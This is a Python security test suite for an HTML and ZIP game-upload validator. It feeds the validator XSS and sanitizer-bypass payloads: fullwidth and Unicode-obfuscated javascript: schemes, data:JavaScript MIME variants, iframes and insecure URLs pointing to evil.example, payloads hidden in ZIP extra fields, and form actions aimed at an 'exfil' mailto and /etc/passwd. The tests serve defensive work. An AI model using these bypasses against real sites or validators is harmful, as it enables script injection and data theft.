"""Wave-2 LOOP-2 Round-3 Lane B: leftover HTML/JS sanitizer bypasses.

Playwright/Chromium is BLOCKED. Browser parse is stdlib html.parser
(convert_charrefs=True). Round-1 CBG-SEC-013–017 and round-2 CBG-SEC-073–077
stay pinned in w2b/r2b and are not re-reported here.
"""
from __future__ import annotations

import io
import os
import struct
import sys
import unicodedata
import unittest
import zlib
import zipfile
from html.parser import HTMLParser
from pathlib import Path


ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

os.environ.setdefault("CBG_DEV", "1")
os.environ.setdefault("CBG_SKIP_DOTENV", "1")
os.environ.setdefault("SECRET_KEY", "w2b-r3b-html-gauntlet-secret-key-32")

from app.services.game_validate import (  # noqa: E402
    _safe_member,
    validate_html_document,
    validate_zip_bytes,
)


CHROMIUM_DIFFERENTIAL_STATUS = (
    "BLOCKED: Playwright/Chromium is not a project dependency; html5lib is not "
    "installed. Heuristic = html.parser + html.unescape + NFKC fold."
)

HTML_SAFE = (
    "<!doctype html><html><body><h1>ok</h1>"
    "<script>document.body.dataset.ready='1'</script></body></html>"
)


def _doc(inner: str) -> str:
    return "<!doctype html><html><body>" + inner + "</body></html>"


def _zip_bytes(files):
    payload = io.BytesIO()
    with zipfile.ZipFile(payload, "w", zipfile.ZIP_DEFLATED) as archive:
        for name, content in files:
            archive.writestr(name, content)
    return payload.getvalue()


def _as_extra(payload: bytes, tag: int = 0x000A) -> bytes:
    """Wrap bytes as a non-ZIP64 extra field (tag 0x000A NTFS-like)."""
    return struct.pack("<HH", tag, len(payload)) + payload


def _zip_with_local_extra(name, payload, local_extra, cd_extra=b""):
    """STORED member whose local extra is not in the CD extra (unread tail)."""
    if isinstance(payload, str):
        payload = payload.encode("utf-8")
    if isinstance(local_extra, str):
        local_extra = local_extra.encode("utf-8")
    if local_extra and local_extra[:2] not in {b"UT", b"ux", struct.pack("<H", 0x000A)}:
        local_extra = _as_extra(local_extra)
    name_b = name.encode("utf-8")
    crc = zlib.crc32(payload) & 0xFFFFFFFF
    fsize = csize = len(payload)
    parts = bytearray()
    parts.extend(
        struct.pack(
            "<4s2B4HL2L2H",
            b"PK\x03\x04",
            20,
            0,
            0,
            0,
            0,
            0,
            crc,
            csize,
            fsize,
            len(name_b),
            len(local_extra),
        )
    )
    parts.extend(name_b)
    parts.extend(local_extra)
    parts.extend(payload)
    cd_start = len(parts)
    cd = (
        struct.pack(
            "<4s4B4HL2L5H2L",
            b"PK\x01\x02",
            20,
            3,
            20,
            0,
            0,
            0,
            0,
            0,
            crc,
            csize,
            fsize,
            len(name_b),
            len(cd_extra),
            0,
            0,
            0,
            0,
            0,
        )
        + name_b
        + cd_extra
    )
    parts.extend(cd)
    parts.extend(
        struct.pack(
            "<4s4H2LH",
            b"PK\x05\x06",
            0,
            0,
            1,
            1,
            len(cd),
            cd_start,
            0,
        )
    )
    return bytes(parts)


LEGITIMATE_HTML = """<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <title>Classroom Quiz</title>
  <link rel="stylesheet" href="styles.css">
  <script type="module" src="game.mjs"></script>
</head>
<body>
  <h1>Classroom Quiz</h1>
  <button onclick="this.textContent='Played'">Play</button>
  <img src="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg'><rect width='1' height='1'/></svg>" alt="">
  <svg xmlns="http://www.w3.org/2000/svg"><circle cx="5" cy="5" r="4"></circle></svg>
  <script>document.body.dataset.ready='1'</script>
</body>
</html>
"""


class _HeuristicParser(HTMLParser):
    """Decoded-attribute oracle plus NFKC fold for leftover encodings."""

    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.findings = []

    def handle_startendtag(self, tag, attrs):
        self.handle_starttag(tag, attrs)

    def handle_starttag(self, tag, attrs):
        raw = (tag or "")
        folded_tag = unicodedata.normalize("NFKC", raw).lower().rsplit(":", 1)[-1]
        if folded_tag in {
            "iframe", "object", "embed", "base", "frame", "frameset",
            "fencedframe", "portal",
        }:
            self.findings.append(folded_tag)
        for name, value in attrs:
            val = value or ""
            compact = "".join(
                ch for ch in unicodedata.normalize("NFKC", val)
                if not (ch.isspace() or unicodedata.category(ch) in {"Cf", "Cs", "Mn"})
            ).lower()
            lname = unicodedata.normalize("NFKC", name or "").lower()
            if lname in {"href", "src", "action", "formaction", "xml:base"} or lname.endswith(":href"):
                if compact.startswith(("javascript:", "vbscript:", "livescript:")):
                    self.findings.append("javascript:")
                if compact.startswith("data:") and any(
                    token in compact for token in (
                        "javascript", "ecmascript", "jscript", "livescript", "vbscript",
                    )
                ):
                    self.findings.append("data-javascript")
                if compact.startswith("http:") or compact.startswith("//"):
                    self.findings.append("insecure-remote")
            if lname in {"srcset", "imagesrcset", "ping", "archive"}:
                raw_chunks = val.split() if lname == "ping" else val.split(",")
                for chunk in raw_chunks:
                    token = "".join(
                        ch for ch in unicodedata.normalize("NFKC", chunk.strip())
                        if not (ch.isspace() or unicodedata.category(ch) in {"Cf", "Cs", "Mn"})
                    ).lower()
                    if lname in {"srcset", "imagesrcset"}:
                        token = token.split(" ", 1)[0] if token else ""
                    if token.startswith("http:") or token.startswith("//"):
                        self.findings.append("insecure-remote")
                    if token.startswith("data:") and "javascript" in token:
                        self.findings.append("data-javascript")
            if lname in {"action", "formaction"}:
                if ":" in compact.split("/", 1)[0] and not compact.startswith("https:"):
                    if not compact.startswith(("#", "?", "./", "../")):
                        self.findings.append("form-scheme")


def browser_heuristic_findings(html: str) -> list[str]:
    parser = _HeuristicParser()
    try:
        folded = unicodedata.normalize("NFKC", html)
    except (ValueError, UnicodeError):
        folded = html
    try:
        parser.feed(folded)
        parser.close()
    except Exception:
        pass
    return list(dict.fromkeys(parser.findings))


class ChromiumBlockTests(unittest.TestCase):
    def test_chromium_and_html5lib_are_blocked_with_reason(self):
        self.assertIn("BLOCKED", CHROMIUM_DIFFERENTIAL_STATUS)
        with self.assertRaises(ModuleNotFoundError):
            __import__("html5lib")


class CbgSec133UnreadZipHtmlTailTests(unittest.TestCase):
    """Unread ZIP local extra / comments applied to HTML members (068 class)."""

    def test_local_extra_iframe_on_safe_index_html_is_rejected(self):
        data = _zip_with_local_extra(
            "index.html",
            HTML_SAFE,
            "<iframe src='https://evil.example/'></iframe>",
        )
        result = validate_zip_bytes(data)
        self.assertFalse(result["ok"], result)
        blob = " ".join(result.get("errors") or []).lower()
        self.assertTrue("iframe" in blob, result.get("errors"))

    def test_mutations_of_unread_html_tails_are_rejected(self):
        samples = {
            "local_extra_javascript": _zip_with_local_extra(
                "index.html",
                HTML_SAFE,
                '<a href="javascript:alert(1)">x</a>',
            ),
            "local_extra_data_js": _zip_with_local_extra(
                "index.html",
                HTML_SAFE,
                '<script src="data:text/javascript,alert(1)"></script>',
            ),
            "local_extra_x_javascript": _zip_with_local_extra(
                "index.html",
                HTML_SAFE,
                '<script src="data:application/x-javascript,alert(1)"></script>',
            ),
            "local_extra_refresh": _zip_with_local_extra(
                "index.html",
                HTML_SAFE,
                '<meta http-equiv="refresh" content="0;url=https://evil.example/">',
            ),
        }
        for label, payload in samples.items():
            with self.subTest(label=label):
                result = validate_zip_bytes(payload)
                self.assertFalse(result["ok"], (label, result))

    def test_member_comment_iframe_is_rejected(self):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as archive:
            info = zipfile.ZipInfo("index.html")
            info.comment = b"<iframe src='https://evil.example/'></iframe>"
            archive.writestr(info, HTML_SAFE)
        result = validate_zip_bytes(buf.getvalue())
        self.assertFalse(result["ok"], result)
        blob = " ".join(result.get("errors") or []).lower()
        self.assertTrue("iframe" in blob, result.get("errors"))

    def test_archive_comment_javascript_is_rejected(self):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as archive:
            archive.writestr("index.html", HTML_SAFE)
            archive.comment = b'<a href="javascript:alert(1)">x</a>'
        result = validate_zip_bytes(buf.getvalue())
        self.assertFalse(result["ok"], result)
        blob = " ".join(result.get("errors") or []).lower()
        self.assertTrue("javascript" in blob, result.get("errors"))

    def test_honest_stored_html_is_still_accepted(self):
        result = validate_zip_bytes(_zip_bytes([("index.html", HTML_SAFE)]))
        self.assertTrue(result["ok"], result)

    def test_benign_timestamp_extra_is_still_accepted(self):
        extra = bytes.fromhex("5554090003c451a36ac451a36a75780b000104f50100000414000000")
        result = validate_zip_bytes(_zip_with_local_extra("index.html", HTML_SAFE, extra, extra))
        self.assertTrue(result["ok"], result)


class CbgSec134NfkcJavascriptIframeTests(unittest.TestCase):
    """NFKC / Mn / Cs fold of javascript: schemes and forbidden embed tags."""

    def test_fullwidth_javascript_scheme_is_rejected(self):
        html = _doc('<a href="ｊavascript:alert(1)">x</a>')
        self.assertIn("javascript:", browser_heuristic_findings(html))
        result = validate_html_document(html)
        self.assertFalse(result["ok"], result)
        blob = " ".join(result["errors"]).lower()
        self.assertTrue("javascript" in blob, result["errors"])

    def test_mutations_of_nfkc_schemes_and_tags_are_rejected(self):
        fw_scheme = "".join(
            chr(ord(ch) + 0xFEE0) if ch.isalnum() else ch for ch in "javascript:"
        )
        samples = {
            "fullwidth_colon": _doc('<a href="javascript：alert(1)">x</a>'),
            "small_colon": _doc('<a href="javascript\ufe55alert(1)">x</a>'),
            "fullwidth_word": _doc(f'<a href="{fw_scheme}alert(1)">x</a>'),
            "variation_selector": _doc('<a href="javascript\ufe0f:alert(1)">x</a>'),
            "fullwidth_iframe": _doc("<ｉframe src='https://evil.example/'></ｉframe>"),
            "fullwidth_iframe_upper": _doc("<ＩFRAME src='https://evil.example/'></ＩFRAME>"),
            "fullwidth_lt_iframe": _doc("＜iframe src='https://evil.example/'＞x"),
            "fullwidth_embed": _doc("<ｅmbed src='https://evil.example/'>"),
            "fullwidth_object": _doc("<ｏbject data='https://evil.example/'></ｏbject>"),
            "fullwidth_base": _doc("<ｂase href='https://evil.example/'>"),
            "fw_slash_data_js": _doc('<script src="data:text／javascript,alert(1)"></script>'),
            "fw_colon_data_js": _doc('<script src="data：text/javascript,alert(1)"></script>'),
            "fw_http_src": _doc('<script src="ｈｔｔｐ://evil.example/x.js"></script>'),
            "form_fw_javascript": _doc(
                "<form action='ｊavascript:alert(1)'><button>x</button></form>"
            ),
            "style_fw_javascript": (
                "<!doctype html><html><style>"
                "a{background:url(ｊavascript:alert(1))}</style></html>"
            ),
            "srcset_fw_javascript": _doc('<img srcset="ｊavascript:alert(1)">'),
        }
        for label, html in samples.items():
            with self.subTest(label=label):
                result = validate_html_document(html)
                self.assertFalse(result["ok"], (label, result))

    def test_css_surrogate_escape_between_scheme_and_colon_is_rejected(self):
        html = (
            "<!doctype html><html><style>"
            "a{background:url(javascript\\d800:alert(1))}</style></html>"
        )
        try:
            result = validate_html_document(html)
        except Exception as exc:
            self.fail(f"validate_html_document raised {type(exc).__name__}: {exc}")
        self.assertFalse(result["ok"], result)

    def test_svg_xmlns_still_accepted(self):
        result = validate_html_document(
            _doc('<svg xmlns="http://www.w3.org/2000/svg"><circle cx="1" cy="1" r="1"/></svg>')
        )
        self.assertTrue(result["ok"], result)


class CbgSec135ImageSrcsetLeftoverTests(unittest.TestCase):
    """URL-list leftovers: ping, archive, CSS image-set strings, srcset data:."""

    def test_ping_second_http_candidate_is_rejected(self):
        html = _doc('<a href="./x" ping="./ok http://evil.example/p">x</a>')
        self.assertIn("insecure-remote", browser_heuristic_findings(html))
        result = validate_html_document(html)
        self.assertFalse(result["ok"], result)
        blob = " ".join(result["errors"]).lower()
        self.assertTrue("remote" in blob, result["errors"])

    def test_mutations_of_url_list_leftovers_are_rejected(self):
        samples = {
            "ping_proto_rel_second": _doc(
                '<a href="./x" ping="./ok //evil.example/p">x</a>'
            ),
            "archive_second_http": _doc(
                '<applet archive="ok.jar,http://evil.example/x.jar">'
            ),
            "image_set_quoted_http": _doc(
                '<div style="background-image: image-set(\'http://evil.example/x.png\' 1x)"></div>'
            ),
            "image_set_src_http": _doc(
                '<div style="background-image: image-set(src(\'http://evil.example/x.png\') 1x)"></div>'
            ),
            "webkit_image_set_quoted": _doc(
                '<div style="background: -webkit-image-set(&quot;//evil.example/x.png&quot; 1x)"></div>'
            ),
            "imagesrcset_x_javascript": _doc(
                '<link rel="preload" as="image" '
                'imagesrcset="data:application/x-javascript,alert(1)">'
            ),
            "srcset_jscript": _doc('<img srcset="data:text/jscript,alert(1)">'),
            "srcset_javascript1_5": _doc(
                '<img srcset="data:text/javascript1.5,alert(1) 1x">'
            ),
            "imagesrcset_fw_http": _doc(
                '<link rel="preload" as="image" imagesrcset="ｈｔｔｐ://evil.example/x.png 1x">'
            ),
            "ping_entity_http": _doc(
                '<a href="./x" ping="./ok &#104;ttp://evil.example/p">x</a>'
            ),
            "image_set_second_quoted": _doc(
                '<div style="background-image:image-set(\'ok.png\' 1x, '
                '\'http://evil.example/x.png\' 2x)"></div>'
            ),
        }
        for label, html in samples.items():
            with self.subTest(label=label):
                result = validate_html_document(html)
                self.assertFalse(result["ok"], (label, result))

    def test_https_imagesrcset_is_still_warning_not_error(self):
        html = _doc(
            '<link rel="preload" as="image" imagesrcset="https://cdn.example/x.png 1x">'
        )
        result = validate_html_document(html)
        self.assertTrue(result["ok"], result)

    def test_relative_ping_is_accepted(self):
        html = _doc('<a href="./x" ping="./beacon">x</a>')
        result = validate_html_document(html)
        self.assertTrue(result["ok"], result)

    def test_zip_css_image_set_http_is_rejected(self):
        payload = _zip_bytes([
            ("index.html", HTML_SAFE),
            ("styles.css", "body{background-image:image-set('http://evil.example/x.png' 1x)}"),
        ])
        result = validate_zip_bytes(payload)
        self.assertFalse(result["ok"], result)


class CbgSec136DataJavascriptMimeLeftoverTests(unittest.TestCase):
    """WHATWG JavaScript MIME leftovers of data:text/javascript (074 class)."""

    def test_script_src_x_javascript_is_rejected(self):
        html = _doc('<script src="data:application/x-javascript,alert(1)"></script>')
        result = validate_html_document(html)
        self.assertFalse(result["ok"], result)
        self.assertTrue(
            any("data:" in item.lower() for item in result["errors"]),
            result["errors"],
        )

    def test_mutations_of_javascript_mimes_are_rejected(self):
        samples = {
            "jscript": _doc('<script src="data:text/jscript,alert(1)"></script>'),
            "text_x_javascript": _doc(
                '<script src="data:text/x-javascript,alert(1)"></script>'
            ),
            "app_x_ecmascript": _doc(
                '<script src="data:application/x-ecmascript,alert(1)"></script>'
            ),
            "text_x_ecmascript": _doc(
                '<script src="data:text/x-ecmascript,alert(1)"></script>'
            ),
            "javascript1_0": _doc(
                '<script src="data:text/javascript1.0,alert(1)"></script>'
            ),
            "javascript1_5": _doc(
                '<script src="data:text/javascript1.5,alert(1)"></script>'
            ),
            "javascript1_5_modulepreload": _doc(
                '<link rel="modulepreload" href="data:text/javascript1.5,alert(1)">'
            ),
            "handler_import_xjs": _doc(
                "<button onclick=\"import('data:application/x-javascript,alert(1)')\">x</button>"
            ),
            "svg_script_xjs": _doc(
                '<svg><script href="data:text/x-javascript,alert(1)"></script></svg>'
            ),
            "style_url_xjs": _doc(
                '<div style="background:url(data:application/x-javascript,alert(1))"></div>'
            ),
            "a_href_jscript": _doc('<a href="data:text/jscript,alert(1)">x</a>'),
            "formaction_jscript": _doc(
                "<form><button formaction='data:text/jscript,alert(1)'>x</button></form>"
            ),
            "upper_xjs": _doc(
                '<script src="DATA:APPLICATION/X-JAVASCRIPT,alert(1)"></script>'
            ),
            "xjs_charset": _doc(
                '<script src="data:application/x-javascript;charset=utf-8;base64,YQ=="></script>'
            ),
        }
        for label, html in samples.items():
            with self.subTest(label=label):
                result = validate_html_document(html)
                self.assertFalse(result["ok"], (label, result))
                self.assertTrue(
                    any("data:" in item.lower() for item in result["errors"]),
                    (label, result["errors"]),
                )

    def test_img_svg_data_url_is_still_accepted(self):
        html = _doc(
            "<img src=\"data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg'></svg>\" alt=\"\">"
        )
        result = validate_html_document(html)
        self.assertTrue(result["ok"], result)

    def test_json_data_url_on_script_src_is_still_not_js_mime(self):
        html = _doc('<script src="data:application/json,alert(1)"></script>')
        result = validate_html_document(html)
        self.assertTrue(result["ok"], result)


class CbgSec137FormActionSchemeTests(unittest.TestCase):
    """Form action/formaction schemes must not rely on CSP alone."""

    def test_mailto_form_action_is_rejected(self):
        html = _doc(
            "<form action='mailto:exfil@evil.example'><button>x</button></form>"
        )
        result = validate_html_document(html)
        self.assertFalse(result["ok"], result)
        blob = " ".join(result["errors"]).lower()
        self.assertTrue("form" in blob or "scheme" in blob, result["errors"])

    def test_mutations_of_non_https_form_schemes_are_rejected(self):
        samples = {
            "file": _doc("<form action='file:///etc/passwd'><button>x</button></form>"),
            "blob": _doc("<form action='blob:https://evil.example/uuid'><button>x</button></form>"),
            "ftp": _doc("<form action='ftp://evil.example/'><button>x</button></form>"),
            "ws": _doc("<form action='ws://evil.example/'><button>x</button></form>"),
            "tel": _doc("<form action='tel:123'><button>x</button></form>"),
            "about": _doc("<form action='about:blank'><button>x</button></form>"),
            "input_formaction_mailto": _doc(
                "<form><input type=submit formaction='mailto:x@evil.example'></form>"
            ),
            "button_formaction_file": _doc(
                "<form><button formaction='file:///etc/passwd'>x</button></form>"
            ),
            "data_xjs_action": _doc(
                "<form action='data:application/x-javascript,alert(1)'><button>x</button></form>"
            ),
            "sms": _doc("<form action='sms:+1555'><button>x</button></form>"),
            "mailto_upper": _doc("<form action='MAILTO:x@evil.example'><button>x</button></form>"),
            "fw_mailto": _doc("<form action='ｍailto:x@evil.example'><button>x</button></form>"),
        }
        for label, html in samples.items():
            with self.subTest(label=label):
                result = validate_html_document(html)
                self.assertFalse(result["ok"], (label, result))

    def test_https_form_action_is_still_allowed_by_validator(self):
        html = _doc(
            "<form action='https://classboardgames.com/dashboard'><button>x</button></form>"
        )
        result = validate_html_document(html)
        self.assertTrue(result["ok"], result)

    def test_relative_form_action_is_accepted(self):
        html = _doc("<form action='submit.json'><button>x</button></form>")
        result = validate_html_document(html)
        self.assertTrue(result["ok"], result)

    def test_player_csp_still_blocks_forms(self):
        import inspect
        from app.routes import api_play

        source = inspect.getsource(api_play._game_document_csp)
        self.assertIn("form-action 'none'", source)
        # D101: a form's Submit reaches the game's own code; form-action 'none' still stops every form from sending.
        self.assertIn('"sandbox allow-scripts allow-pointer-lock allow-forms; "', source)


class UnicodeFoldDoesNotRaiseTests(unittest.TestCase):
    """076 leftover: decoded/CSS surrogates must not escape as exceptions."""

    def test_css_surrogate_escape_does_not_raise(self):
        html = (
            "<!doctype html><html><style>"
            "a{background:url(\\d800javascript:alert(1))}</style></html>"
        )
        try:
            result = validate_html_document(html)
        except Exception as exc:
            self.fail(f"validate_html_document raised {type(exc).__name__}: {exc}")
        self.assertFalse(result["ok"], result)

    def test_entity_surrogate_document_does_not_raise(self):
        html = _doc("&#xD800; classroom")
        try:
            result = validate_html_document(html)
        except Exception as exc:
            self.fail(f"validate_html_document raised {type(exc).__name__}: {exc}")
        self.assertTrue(result["ok"], result)

    def test_safe_member_surrogate_still_none(self):
        try:
            safe = _safe_member("\ud800index.html")
        except Exception as exc:
            self.fail(f"_safe_member raised {type(exc).__name__}: {exc}")
        self.assertIsNone(safe)


class DifferentialHarnessRound3Tests(unittest.TestCase):
    CORPUS = {
        "fw_javascript": _doc('<a href="ｊavascript:alert(1)">x</a>'),
        "fw_iframe": _doc("<ｉframe src='https://evil.example/'></ｉframe>"),
        "x_javascript": _doc('<script src="data:application/x-javascript,alert(1)"></script>'),
        "ping_second_http": _doc('<a href="./x" ping="./ok http://evil.example/p">x</a>'),
        "mailto_form": _doc("<form action='mailto:exfil@evil.example'><button>x</button></form>"),
        "legit": LEGITIMATE_HTML,
    }

    def test_heuristic_hits_are_rejected_by_server(self):
        for label, html in self.CORPUS.items():
            with self.subTest(label=label):
                heuristic = browser_heuristic_findings(html)
                result = validate_html_document(html)
                if heuristic and label != "legit":
                    self.assertFalse(
                        result["ok"],
                        f"{label}: heuristic {heuristic} but server accepted {result}",
                    )

    def test_legitimate_classroom_game_is_accepted(self):
        result = validate_html_document(LEGITIMATE_HTML)
        self.assertTrue(result["ok"], result)


if __name__ == "__main__":
    unittest.main()
